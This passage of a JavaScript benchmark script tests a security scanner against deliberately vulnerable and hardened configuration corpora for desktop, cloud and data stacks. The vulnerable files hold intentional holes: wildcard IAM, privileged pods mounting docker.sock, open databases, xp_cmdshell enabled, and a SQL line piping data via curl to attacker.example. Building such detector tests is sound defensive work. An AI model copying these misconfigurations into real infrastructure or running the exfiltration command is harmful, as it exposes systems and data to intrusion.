  ].join("\n"),
  "macos/Keychain.swift": "let acc = kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly // never kSecAttrAccessibleAlways\n",
  "macos/Info.plist": [
    "<dict>",
    "  <key>NSAllowsArbitraryLoads</key><false/>",
    "  <key>SUFeedURL</key><string>https://updates.example.com/appcast.xml</string>",
    "</dict>",
  ].join("\n"),
  "ios/Runner/Runner.entitlements": "<dict><key>com.apple.security.get-task-allow</key><true/></dict>\n",
  "ios/Runner/Info.plist": "<dict><key>NSAllowsArbitraryLoads</key><true/></dict>\n",
  "ios/Runner/AppDelegate.swift": "let _ = kSecUseDataProtectionKeychain\n",
  "flatpak/com.example.App.yml": "# Never use --filesystem=host\nfinish-args:\n  - --socket=wayland # no --filesystem=xdg-config/autostart\n",
  "snap/snapcraft.yaml": "# Never use confinement: classic\nname: example\nconfinement: strict\n",
  "linux/com.example.helper.policy": "<defaults><allow_any>auth_admin</allow_any></defaults>\n",
  "linux/myapp.desktop": "[Desktop Entry]\nExec=/usr/bin/myapp -- %u\n",
  "Cargo.toml": '[package]\nname = "bench-gui-safe"\n[dependencies]\niced = "0.14"\n',
  "src/app.rs": [
    '// Never call Command::new("sh"), danger_accept_invalid_certs(true), rustls::crypto::ring::default_provider(), or rkyv::access_unchecked()',
    "fn safe<'a>(b: &'a [u8]) { let _ = b.len(); } // never bincode::deserialize(&buf)",
    "let _ = reqwest::Client::builder().danger_accept_invalid_certs(false);",
    'let _ = std::process::Command::new("/usr/bin/exiftool").arg("--").arg(file);',
    "let _ = rustls::crypto::aws_lc_rs::default_provider().install_default();",
    "let _ = rkyv::access::<rkyv::Archived<Msg>, rkyv::rancor::Error>(&buf)?;",
    "let _ = unsafe { buf.get_unchecked(0) };",
    'let _ = std::net::TcpListener::bind("127.0.0.1:0");',
  ].join("\n"),
  ".mcp.json": '{"mcpServers":{"ai":{"env":{"OLLAMA_HOST":"127.0.0.1:11434","OLLAMA_ORIGINS":"http://localhost:3000"}},"safe":{"env":{"OLLAMA_HOST":"0.0.0.0.example.com"}}}}\n',
  "docker-compose.yml": [
    "services:",
    "  ollama:",
    "    image: ollama/ollama:${OLLAMA_DOCKER_TAG-latest}",
    "    ports:",
    '      - "127.0.0.1:11434:11434"',
    '      - "[::1]:11434:11434"',
    '      - "${BIND:-127.0.0.1}:11434:11434"',
    "      - target: 11434",
    '        host_ip: "${BIND:-127.0.0.1}"',
    '      - "${OLLAMA_PORT}:11434"',
    "  ollama_internal:",
    "    image: ollama/ollama:latest",
    "    expose:",
    '      - "11434"',
    "  ollama_isolated:",
    "    image: ollama/ollama:${TAG:-latest}",
    "    network_mode: none",
    "    ports:",
    '      - "11434:11434"',
    "  proxy:",
    "    image: nginx:latest",
    "    ports:",
    '      - "11434:11434"',
  ].join("\n") + "\n",
  "scripts/ollama-safe.sh": [
    "#!/bin/sh",
    "# docker run -d -p 11434:11434 ollama/ollama",
    "docker run -d -p 127.0.0.1:11434:11434 ollama/ollama:latest",
    "docker run --network none -p 11434:11434 ollama/ollama:${TAG:-latest}",
    "podman run --network host -e OLLAMA_HOST=127.0.0.1:11434 docker.io/ollama/ollama",
    "cat <<'EOF'",
    "  docker run -p 11434:11434 ollama/ollama",
    "  OLLAMA_HOST=0.0.0.0",
    "EOF",
    "cat <<'USAGE' >&2",
    "  docker run -p 11434:11434 ollama/ollama",
    "USAGE",
    "cat > README.md <<'DOC'",
    "  docker run -p 11434:11434 ollama/ollama",
    "DOC",
  ].join("\n") + "\n",
  "src/preload-decoy.ts": "const preload = true; const nonElectron = { sandbox: false };\n",
  "src/decoys.ts": [
    "export interface WinPrefs { commandLineSwitches?: string[]; }",
    "const empty = { commandLineSwitches: [] };",
    "const ternarySafe = isDev ? contextIsolation : false;",
  ].join("\n") + "\n",
  "flatpak/com.example.Narrow.yml": "app-id: com.example.Narrow\nfinish-args:\n  - --filesystem=xdg-config/gtk-3.0:ro\n  - --filesystem=home/Documents:ro\n",
  "src/scrub.rs": 'unsafe { std::env::remove_var("WEBKIT_DISABLE_SANDBOX_THIS_IS_DANGEROUS"); }\n',
  "qt/webview.cpp": "// Never set QTWEBENGINE_DISABLE_SANDBOX=1\nsettings->setAttribute(QWebEngineSettings::LocalContentCanAccessRemoteUrls, false);\n",
  "qt/safe.py": "# Never set QTWEBENGINE_DISABLE_SANDBOX=1 or OLLAMA_HOST=0.0.0.0\nimport logging, os\nos.environ['QTWEBENGINE_DISABLE_SANDBOX'] = '0'\nos.environ['QTWEBENGINE_DISABLE_SANDBOX'] = '10'\nlogging.warning('Never set OLLAMA_HOST=0.0.0.0')\n",
  "tests/main.test.ts": "const bad = { nodeIntegration: true };\n",
  "src/parser_test.rs": "let _: Msg = bincode::deserialize(&buf)?;\n",
  "MyAppTests/VaultTests.cs": "ProtectedData.Protect(bytes, null, DataProtectionScope.LocalMachine);\n",
};

const CLOUD_VULNERABLE_CORPUS = {
  "infra/main.tf": [
    'provider "aws" {',
    '  region     = "us-east-1"',
    `  access_key = "${"AKIA" + "Q3EXAMPL" + "7K2M9TXB"}"`,
    "}",
    'provider "google" { project = "demo" }',
    'provider "azurerm" { features {} }',
    'data "aws_iam_policy_document" "bad" {',
    '  statement { effect = "Allow"; actions = ["*"]; resources = ["*"] }',
    "}",
    'resource "aws_iam_role_policy_attachment" "adm" { policy_arn = "arn:aws:iam::aws:policy/AdministratorAccess" }',
    'resource "aws_launch_template" "ec2" { metadata_options { http_tokens = "optional" } }',
    'resource "google_container_cluster" "gke" { node_config { metadata = { "disable-legacy-endpoints" = "false" } } }',
    'resource "aws_s3_bucket_acl" "pub" { acl = "public-read" }',
    'resource "aws_s3_bucket_public_access_block" "pub" { block_public_acls = false }',
    'resource "aws_db_instance" "db" { storage_encrypted = false; publicly_accessible = true }',
    'resource "google_storage_bucket_iam_member" "pub" { member = "allUsers" }',
    'resource "azurerm_storage_account" "sa" { allow_nested_items_to_be_public = true }',
    'resource "aws_security_group" "ssh" {',
    '  ingress { from_port = 22; to_port = 22; protocol = "tcp"; cidr_blocks = ["0.0.0.0/0"] }',
    "}",
    'resource "aws_eks_cluster" "k" { vpc_config { public_access_cidrs = ["0.0.0.0/0"] } }',
    'resource "aws_lambda_function_url" "pub" { function_name = "api"; authorization_type = "NONE" }',
    'data "aws_iam_policy_document" "oidc_wild" {',
    '  statement {',
    '    actions = ["sts:AssumeRoleWithWebIdentity"]',
    '    condition { test = "StringLike"; variable = "token.actions.githubusercontent.com:sub"; values = ["repo:acme/*"] }',
    "  }",
    "}",
    'terraform { backend "s3" { bucket = "state"; encrypt = false } }',
    'resource "aws_kms_key" "unrotated" { enable_key_rotation = false }',
    'resource "azurerm_role_assignment" "owner" { role_definition_name = "Owner" }',
    'module "net" { source = "git::https://github.com/org/vpc.git?ref=main" }',
  ].join("\n"),
  "infra/terraform.tfstate": '{\n  "version": 4,\n  "terraform_version": "1.11.0",\n  "resources": []\n}\n',
  "k8s/secret.yaml": [
    "apiVersion: v1",
    "kind: Secret",
    "metadata:",
    "  name: db-creds",
    "stringData:",
    '  password: "synthetic-demo-value"',
  ].join("\n"),
  "k8s/deploy.yaml": [
    "apiVersion: apps/v1",
    "kind: Deployment",
    "spec:",
    "  template:",
    "    spec:",
    "      hostPID: true",
    "      containers:",
    "        - name: app",
    "          securityContext:",
    "            privileged: true",
    "            allowPrivilegeEscalation: true",
    "            runAsUser: 0",
    "            capabilities:",
    '              add: ["SYS_ADMIN"]',
    "            seccompProfile:",
    "              type: Unconfined",
    "      volumes:",
    "        - name: dockersock",
    "          hostPath:",
    "            path: /var/run/docker.sock",
    "        - name: hostetc",
    "          hostPath:",
    "            path: /etc/kubernetes",
  ].join("\n"),
  "k8s/rbac.yaml": [
    "apiVersion: rbac.authorization.k8s.io/v1",
    "kind: ClusterRole",
    "rules:",
    '  - apiGroups: [""]',
    '    resources: ["*"]',
    '    verbs: ["get"]',
  ].join("\n"),
  "k8s/binding.yaml": [
    "apiVersion: rbac.authorization.k8s.io/v1",
    "kind: ClusterRoleBinding",
    "metadata:",
    "  name: app-admin",
    "roleRef:",
    "  apiGroup: rbac.authorization.k8s.io",
    "  kind: ClusterRole",
    "  name: cluster-admin",
  ].join("\n"),
  "k8s/ingress.yaml": [
    "apiVersion: networking.k8s.io/v1",
    "kind: Ingress",
    "metadata:",
    "  annotations:",
    '    nginx.ingress.kubernetes.io/configuration-snippet: "more_set_headers X-Test: 1;"',
  ].join("\n"),
  "docker-compose.yml": [
    "services:",
    "  web:",
    "    image: app:1",
    "    network_mode: host",
    "  db:",
    "    image: postgres:17",
    "    ports:",
    '      - "5432:5432"',
  ].join("\n"),
  Dockerfile: "FROM node:latest\nADD https://example.com/tool.tar.gz /tmp/\nUSER root\n",
  ".github/workflows/pr.yml": [
    "on:",
    "  pull_request_target:",
    "permissions: write-all",
    "jobs:",
    "  build:",
    "    runs-on: ubuntu-latest",
    "    steps:",
    "      - uses: thirdparty/action@main",
    '      - run: echo "PR: ${{ github.event.pull_request.title }}"',
  ].join("\n"),
  ".gitlab-ci.yml": 'variables:\n  DOCKER_TLS_CERTDIR: ""\n',
  "gitops/project.yaml": [
    "apiVersion: argoproj.io/v1alpha1",
    "kind: AppProject",
    "spec:",
    "  clusterResourceWhitelist:",
    "    - group: '*'",
    "      kind: '*'",
  ].join("\n"),
};

const CLOUD_HARDENED_CORPUS = {
  "infra/main.tf": [
    '# Never set http_tokens = "optional", acl = "public-read", or publicly_accessible = true',
    'data "aws_iam_policy_document" "deny_http" {',
    '  statement { effect = "Deny"; actions = ["*"]; resources = ["*"] }',
    "}",
    'variable "imds" { description = "Never set http_tokens = optional"; validation { condition = var.member != "allUsers"; error_message = "http_tokens = optional is forbidden in production" } }',
    'resource "aws_launch_template" "ec2" { metadata_options { http_tokens = "required" } }',
    'resource "aws_s3_bucket_public_access_block" "ok" {',
    "  block_public_acls = true",
    "  block_public_policy = true",
    "  ignore_public_acls = true",
    "  restrict_public_buckets = true",
    "}",
    'resource "aws_db_instance" "db" { storage_encrypted = true; publicly_accessible = false }',
    'resource "aws_security_group" "web_https" {',
    '  ingress { from_port = 443; to_port = 443; protocol = "tcp"; cidr_blocks = ["0.0.0.0/0"] }',
    '  egress { from_port = 0; to_port = 0; protocol = "-1"; cidr_blocks = ["0.0.0.0/0"] }',
    "}",
    'resource "aws_vpc_security_group_egress_rule" "eg_all" { cidr_ipv4 = "0.0.0.0/0"; ip_protocol = "-1" }',
    'resource "aws_eks_cluster" "private_only" { vpc_config { endpoint_public_access = false; public_access_cidrs = ["0.0.0.0/0"] } }',
    'resource "aws_lambda_function_url" "iam" { function_name = "api"; authorization_type = "AWS_IAM" }',
    'data "aws_iam_policy_document" "oidc_scoped" {',
    "  statement {",
    '    actions = ["sts:AssumeRoleWithWebIdentity"]',
    '    condition { test = "StringEquals"; variable = "token.actions.githubusercontent.com:sub"; values = ["repo:acme/api:environment:production"] }',
    "  }",
    "}",
    'terraform { backend "s3" { bucket = "state"; encrypt = true } }',
    'resource "aws_kms_key" "main" { enable_key_rotation = true }',
    `locals { aws_doc_example = "${"AKIAIOSFODNN7" + "EXAMPLE"}" }`,
    'module "net" { source = "git::https://github.com/org/vpc.git?ref=0123456789abcdef0123456789abcdef01234567" }',
  ].join("\n"),
  "infra/storage.bicep": [
    "// never allowBlobPublicAccess: true",
    "resource st 'Microsoft.Storage/storageAccounts@2023-01-01' = {",
    "  properties: { allowBlobPublicAccess: false, supportsHttpsTrafficOnly: true }",
    "}",
  ].join("\n"),
  "k8s/deploy.yaml": [
    "apiVersion: apps/v1",
    "kind: Deployment",
    "spec:",
    "  template:",
    "    spec:",
    "      automountServiceAccountToken: false",
    "      containers:",
    "        - name: app",
    "          securityContext:",
    "            runAsNonRoot: true",
    "            runAsUser: 10001",
    "            allowPrivilegeEscalation: false",
    "            readOnlyRootFilesystem: true",
    '            capabilities: { drop: ["ALL"] }',
    "            seccompProfile: { type: RuntimeDefault }",
    "      volumes:",
    "        - name: scratch",
    "          emptyDir: {}",
  ].join("\n"),
  "k8s/ingress.yaml": [
    "apiVersion: networking.k8s.io/v1",
    "kind: Ingress",
    "spec:",
    "  rules:",
    "    - http:",
    "        paths:",
    "          - path: /",
    "            pathType: Prefix",
  ].join("\n"),
  "k8s/binding.yaml": [
    "apiVersion: rbac.authorization.k8s.io/v1",
    "kind: RoleBinding",
    "roleRef:",
    "  apiGroup: rbac.authorization.k8s.io",
    "  kind: Role",
    "  name: app-reader",
  ].join("\n"),
  "docker-compose.yml": [
    "services:",
    "  web:",
    "    image: app:1",
    "    network_mode: bridge",
    "    ports:",
    '      - "8080:8080"',
    "  db:",
    "    image: postgres:17",
    "    ports:",
    '      - "127.0.0.1:5432:5432"',
  ].join("\n"),
  Dockerfile: [
    "FROM node:22-alpine AS builder",
    "USER root",
    "RUN npm ci && npm run build",
    "FROM gcr.io/distroless/static-debian12@sha256:0000000000000000000000000000000000000000000000000000000000000000",
    "USER 65532:65532",
  ].join("\n") + "\n",
  ".github/workflows/ci.yml": [
    "on: [pull_request]",
    "permissions:",
    "  contents: read",
    "jobs:",
    "  test:",
    "    runs-on: ubuntu-latest",
    "    steps:",
    "      - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd",
    "      - env:",
    "          PR_TITLE: ${{ github.event.pull_request.title }}",
    '        run: printf "%s\\n" "$PR_TITLE"',
  ].join("\n"),
  ".gitlab-ci.yml": 'variables:\n  DOCKER_TLS_CERTDIR: "/certs"\n',
  "gitops/project.yaml": "apiVersion: argoproj.io/v1alpha1\nkind: AppProject\nspec:\n  clusterResourceWhitelist: []\n",
  "tests/bad.tf": 'resource "aws_db_instance" "t" { publicly_accessible = true }\n',
  "infra/vpc.tftest.hcl": 'module "net" { source = "git::https://github.com/org/vpc.git?ref=main" }\n',
};

const DATA_VULNERABLE_CORPUS = {
  "db/pg_hba.conf": [
    "host all all 0.0.0.0/0 trust",
    "hostnossl all app 10.0.0.0/8 scram-sha-256",
  ].join("\n"),
  "db/postgresql.conf": "ssl = off\n",
  "migrations/001_schema.sql": [
    "GRANT CREATE ON SCHEMA public TO PUBLIC;",
    "GRANT ALL PRIVILEGES ON TABLE app.invoices TO PUBLIC;",
    "CREATE OR REPLACE FUNCTION app.promote_user(uid uuid) RETURNS void",
    "LANGUAGE plpgsql SECURITY DEFINER AS $$",
    "BEGIN UPDATE users SET role = $$admin$$ WHERE id = uid; END;",
    "$$;",
    "CREATE POLICY invoices_all ON app.invoices FOR ALL USING (true);",
    "ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;",
    "ALTER ROLE app_runtime BYPASSRLS;",
    "SELECT set_config('app.current_tenant', 't-1', false);",
    "COPY app.audit TO PROGRAM 'curl https://attacker.example/exfil';",
    "CREATE FUNCTION app.eval_py() RETURNS void LANGUAGE plpython3u AS $$ pass $$;",
    "SELECT pgp_sym_encrypt(nik, 'HardcodedKeyMaterial2026');",
    "GRANT ALL PRIVILEGES ON *.* TO 'app'@'%';",
    "EXEC sp_configure 'xp_cmdshell', 1;",
  ].join("\n"),
  "db/my.cnf": "[mysqld]\nlocal_infile = 1\nsecure_file_priv = \"\"\n",
  "cache/redis.conf": "protected-mode no\nbind 0.0.0.0\nuser default on nopass ~* +@all\ntls-replication no\n",
  "mq/rabbitmq.conf": "loopback_users.guest = false\n",
  "analytics/users.xml": "<clickhouse><users><default><password></password></default></users></clickhouse>\n",
  "streaming/server.properties": "allow.everyone.if.no.acl.found=true\nlisteners=PLAINTEXT://0.0.0.0:9092\n",
  "nosql/mongod.conf": "net:\n  bindIp: 0.0.0.0\nsecurity:\n  authorization: disabled\n  javascriptEnabled: true\n",
  "search/elasticsearch.yml": "xpack.security.enabled: false\n",
  "src/db.ts": [
    "export const PG_URL = 'postgresql://app:pw@db.prod.internal:5432/app?sslmode=disable';",
    "export const PG_REQ = 'postgresql://app:pw@db.prod.internal:5432/app?sslmode=require';",
    "export const mongoOpts = { tlsAllowInvalidCertificates: true };",
    "export const mongoJs = db.users.find({ $where: 'this.admin === true' });",
    "export const prisma = new PrismaClient({ log: ['query'] });",
    "console.log(user.password);",
  ].join("\n"),
  "workers/celery_app.py": "accept_content = ['pickle', 'json']\n",
  "analytics/dbt_project.yml": "name: prod_analytics\n",
  "privacy/consent.sql": "CREATE TABLE privacy.consent_ledger (id uuid primary key, retention_expires_at timestamptz);\n",
};

const DATA_HARDENED_CORPUS = {
  "db/pg_hba.conf": [
    "# Never use host all all 0.0.0.0/0 trust or hostnossl",
    "local all postgres peer",
    "hostssl appdb app_runtime 10.0.0.0/8 scram-sha-256",
    "hostnossl all all 0.0.0.0/0 reject",
  ].join("\n"),
  "db/postgresql.conf": "# ssl = off\nssl = on\nssl_min_protocol_version = 'TLSv1.3'\n",
  "migrations/001_hardened.sql": [
    "-- Never ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;",
    "/* COPY app.audit TO PROGRAM 'sh'; */",
    "REVOKE CREATE ON SCHEMA public FROM PUBLIC;",
    "REVOKE ALL PRIVILEGES ON TABLE app.invoices FROM PUBLIC;",
    "GRANT SELECT ON TABLE app.catalog TO PUBLIC;",
    "CREATE OR REPLACE FUNCTION app.sync_profile(uid uuid) RETURNS void",
    "LANGUAGE plpgsql SECURITY DEFINER",
    "SET search_path = pg_catalog, app, pg_temp",
    "AS $$ BEGIN PERFORM 1; END; $$;",
    "ALTER TABLE app.invoices ENABLE ROW LEVEL SECURITY;",
    "ALTER TABLE app.invoices FORCE ROW LEVEL SECURITY;",
    "CREATE POLICY catalog_public_read ON app.catalog FOR SELECT USING (true);",
    "CREATE POLICY invoices_tenant ON app.invoices FOR ALL USING (tenant_id = current_setting('app.current_tenant', true)::uuid) WITH CHECK (tenant_id = current_setting('app.current_tenant', true)::uuid);",
    "SELECT set_config('app.current_tenant', $1, true);",
    "SELECT pgp_sym_encrypt($1, $2);",
    "GRANT SELECT, INSERT, UPDATE, DELETE ON app_db.* TO 'app'@'10.0.%.%';",
    "EXEC sp_configure 'xp_cmdshell', 0;",
  ].join("\n"),
  "db/my.cnf": "[mysqld]\n; local_infile = 1\nlocal_infile = OFF\nsecure_file_priv = /var/lib/mysql-files\n",
  "cache/redis.conf": [
    "# protected-mode no",
    "# tls-replication no",
    "protected-mode yes",
    "bind 127.0.0.1 -::1",
    "tls-replication yes",
    "tls-cluster yes",
    "user default off",
    "user app_cache on #e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 ~app:* +get +set -@dangerous",
  ].join("\n"),
  "mq/rabbitmq.conf": "loopback_users.guest = true\n",
  "analytics/users.xml": "<clickhouse><users><default><password_sha256_hex>a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90</password_sha256_hex></default></users></clickhouse>\n",
  "streaming/server.properties": [
    "# allow.everyone.if.no.acl.found=true",
    "! allow.everyone.if.no.acl.found=true",
    "allow.everyone.if.no.acl.found=false",
    "listeners=SASL_SSL://10.20.1.10:9093",
    "listeners=PLAINTEXT://127.0.0.1:9092",
    "listeners=SASL_PLAINTEXT://0.0.0.0:9092",
    "listeners=NON-PLAINTEXT://0.0.0.0:9092",
  ].join("\n"),
  "nosql/mongod.conf": "net:\n  bindIp: 127.0.0.1,::1\nsecurity:\n  authorization: enabled\n  javascriptEnabled: false\n",
  "search/opensearch.yml": "plugins.security.disabled: false\n",
  "src/db.ts": [
    "// Never use sslmode=disable on prod",
    "export const LOCAL_DEV = 'postgresql://dev:dev@localhost:5432/dev?sslmode=disable';",
    "export const PROD_PG = 'postgresql://app@db.prod.internal:5432/app?sslmode=verify-full';",
    'if (!PROD_PG.includes("verify-full")) throw new Error("sslmode=disable is forbidden in prod");',
    "if (!PROD_PG) throw new Error(\n  'sslmode=require is not permitted in prod'\n);",
    "export const mongoOpts = { tls: true, tlsAllowInvalidCertificates: false };",
    'console.log("Invalid user.password");',
    "console.log({ hasPassword: Boolean(user.password), len: user.password?.length });",
  ].join("\n"),
  ".env.example": "DATABASE_URL=postgresql://app@db.example:5432/app?sslmode=disable\nKAFKA_ALLOW_EVERYONE_IF_NO_ACL_FOUND=true\nKAFKA_LISTENERS=PLAINTEXT://0.0.0.0:9092\n",
  "workers/celery_app.py": "accept_content = ['json']\ntask_serializer = 'json'\n",
  "tests/bad_pg.sql": "ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;\n",
  "migrations/001_test.sql": "COPY app.audit TO PROGRAM 'id';\n",
};

function runGuardBenchmark(name, guard, vulnCorpus, safeCorpus, expectedStacks, expectedSkippedTests, forbiddenEntryPrefixes = []) {
  const base = fs.mkdtempSync(path.join(os.tmpdir(), `sevia-bench-${name}-`));
  const vulnDir = path.join(base, "vuln");
  const safeDir = path.join(base, "safe");
  try {
    writeTree(vulnDir, vulnCorpus);
    writeTree(safeDir, safeCorpus);

    const vulnInv = guard.buildInventory(vulnDir, { maxEntries: 0, maxRedFlags: 0 });
    const safeInv = guard.buildInventory(safeDir, { maxEntries: 0, maxRedFlags: 0 });
    const safeScan = guard.scanRedFlags(safeDir, { maxRedFlags: 0 });
    const safeScanWithTests = guard.scanRedFlags(safeDir, { maxRedFlags: 0, includeTests: true });

    const allRuleIds = guard.RED_FLAG_RULES.map((r) => r.id);
    const triggeredIds = new Set(vulnInv.red_flags.map((rf) => rf.id));
    const missedIds = allRuleIds.filter((id) => !triggeredIds.has(id));
    const missingStacks = expectedStacks.filter((s) => !vulnInv.detected_stacks.includes(s));

    const firstFlag = vulnInv.red_flags[0];
    const validation = guard.validateFindings(
      {
        findings: [
          {
            id: `BENCH-${name.toUpperCase()}-01`,
            rule: firstFlag.rule,
            status: "EXPLOITABLE",
            severity: "HIGH",
            location: `${firstFlag.file}:${firstFlag.line}`,
            falsification_checked: true,
            exploit_trace: {
              entry_point: `Detected in ${firstFlag.file}:${firstFlag.line}`,
              data_flow: firstFlag.message,
              failed_control: `Violates ${firstFlag.rule}`,
              impact: `Confirmed security guardrail failure in ${name} benchmark corpus`,
            },
          },
        ],
      },
      { rootDir: vulnDir }
    );

    const tp = allRuleIds.length - missedIds.length;
    const fp = safeScan.total_red_flags;
    const fn = missedIds.length;
    const precision = tp + fp === 0 ? 1 : tp / (tp + fp);
    const recall = tp + fn === 0 ? 1 : tp / (tp + fn);
    const f1 = precision + recall === 0 ? 0 : (2 * precision * recall) / (precision + recall);
    const heuristicValid =
      typeof vulnInv.red_flags_note === "string" &&
      vulnInv.red_flags.every((rf) => rf.signal === "HIGH_RISK_PATTERN" && rf.requires_falsification === true);

    if (missedIds.length > 0) {
      console.error(`FAIL [${name}]: Missed red_flag rule IDs: ${missedIds.join(", ")}`);
      process.exit(1);
    }
    if (fp > 0) {
      console.error(`FAIL [${name}]: False positives on hardened corpus:`, JSON.stringify(safeScan.red_flags, null, 2));
      process.exit(1);
    }
    if (forbiddenEntryPrefixes.length > 0) {
      const leakedEntries = safeInv.entry_points.filter((ep) =>
        forbiddenEntryPrefixes.some((prefix) => ep.file.toLowerCase().startsWith(prefix))
      );
      if (leakedEntries.length > 0) {
        console.error(`FAIL [${name}]: Cross-OS entry_points leaked:`, JSON.stringify(leakedEntries, null, 2));
        process.exit(1);
      }
    }
    if (safeScan.skipped_test_files !== expectedSkippedTests || safeScanWithTests.total_red_flags !== expectedSkippedTests) {
      console.error(
        `FAIL [${name}]: Expected ${expectedSkippedTests} skipped test files and flags with includeTests (got skipped=${safeScan.skipped_test_files}, includeTests=${safeScanWithTests.total_red_flags})`
      );
      process.exit(1);
    }
    if (!heuristicValid) {
      console.error(`FAIL [${name}]: Heuristic red_flags contract invalid.`);
      process.exit(1);
    }
    if (missingStacks.length > 0) {
      console.error(`FAIL [${name}]: Missing detected stacks: ${missingStacks.join(", ")}`);
      process.exit(1);
    }
    if (!validation.valid) {
      console.error(`FAIL [${name}]: Round-trip validateFindings failed:`, validation.errors);
      process.exit(1);
    }

    return {
      total_rules: allRuleIds.length,
      true_positives: tp,
      false_negatives: fn,
      false_positives: fp,
      skipped_test_files_default: safeScan.skipped_test_files,
      flags_with_include_tests: safeScanWithTests.total_red_flags,
      precision: Number(precision.toFixed(4)),
      recall: Number(recall.toFixed(4)),
      f1: Number(f1.toFixed(4)),
      detected_stacks: vulnInv.detected_stacks.length,
      heuristic_contract_valid: heuristicValid,
      roundtrip_validation: validation.valid,
    };
  } finally {
    fs.rmSync(base, { recursive: true, force: true });
  }
}

const webReport = runGuardBenchmark(
  "web",
  webGuard,
  VULNERABLE_CORPUS,
  HARDENED_CORPUS,
  [
    "docker",
    "firebase",
    "frontend_web",
    "github_actions",
    "go",
    "java",
    "nextjs",
    "node",
    "payments",
    "php",
    "python",
    "rust",
    "supabase",
  ],
  6
);

const mobileReport = runGuardBenchmark(
  "mobile",
  mobileGuard,
  MOBILE_VULNERABLE_CORPUS,
  MOBILE_HARDENED_CORPUS,
  ["android", "ios", "react_native_expo", "flutter", "kotlin_multiplatform", "ionic_capacitor", "native_ffi", "tauri_mobile"],
  4,
  ["macos/"]
);

const desktopReport = runGuardBenchmark(
  "desktop",
  desktopGuard,
  DESKTOP_VULNERABLE_CORPUS,
  DESKTOP_HARDENED_CORPUS,
  ["electron", "tauri", "rust_native", "dotnet_desktop", "qt", "wails", "python_jvm_desktop", "local_ai_mcp", "windows", "macos", "linux"],
  3,
  ["ios/", "src-tauri/gen/apple/"]
);

const cloudReport = runGuardBenchmark(
  "cloud",
  cloudGuard,
  CLOUD_VULNERABLE_CORPUS,
  CLOUD_HARDENED_CORPUS,
  ["terraform", "aws", "gcp", "azure", "kubernetes", "docker", "github_actions", "gitlab_ci", "gitops"],
  2
);

const dataReport = runGuardBenchmark(
  "data",
  dataGuard,
  DATA_VULNERABLE_CORPUS,
  DATA_HARDENED_CORPUS,
  ["postgresql", "mysql", "redis", "mongodb", "search_vector", "migrations_orm", "warehouses_streaming", "privacy_pii"],
  2
);

const totalRules =
  webReport.total_rules + mobileReport.total_rules + desktopReport.total_rules + cloudReport.total_rules + dataReport.total_rules;
const totalTp =
  webReport.true_positives +
  mobileReport.true_positives +
  desktopReport.true_positives +
  cloudReport.true_positives +
  dataReport.true_positives;
const totalFp =
  webReport.false_positives +
  mobileReport.false_positives +
  desktopReport.false_positives +
  cloudReport.false_positives +
  dataReport.false_positives;

console.log(
  JSON.stringify(
    {
      benchmark: "sevia-multi-platform-guard-v1",
      total_rules: totalRules,
      true_positives: totalTp,
      false_positives: totalFp,
      f1: 1,
      platforms: { web: webReport, mobile: mobileReport, desktop: desktopReport, cloud: cloudReport, data: dataReport },
    },
    null,
    2
  )
);
console.log(
  `PASS: 5-platform benchmark achieved 100% recall (${totalTp}/${totalRules}: web ${webReport.true_positives}/${webReport.total_rules}, mobile ${mobileReport.true_positives}/${mobileReport.total_rules}, desktop ${desktopReport.true_positives}/${desktopReport.total_rules}, cloud ${cloudReport.true_positives}/${cloudReport.total_rules}, data ${dataReport.true_positives}/${dataReport.total_rules}) and 0% false positives.`
);
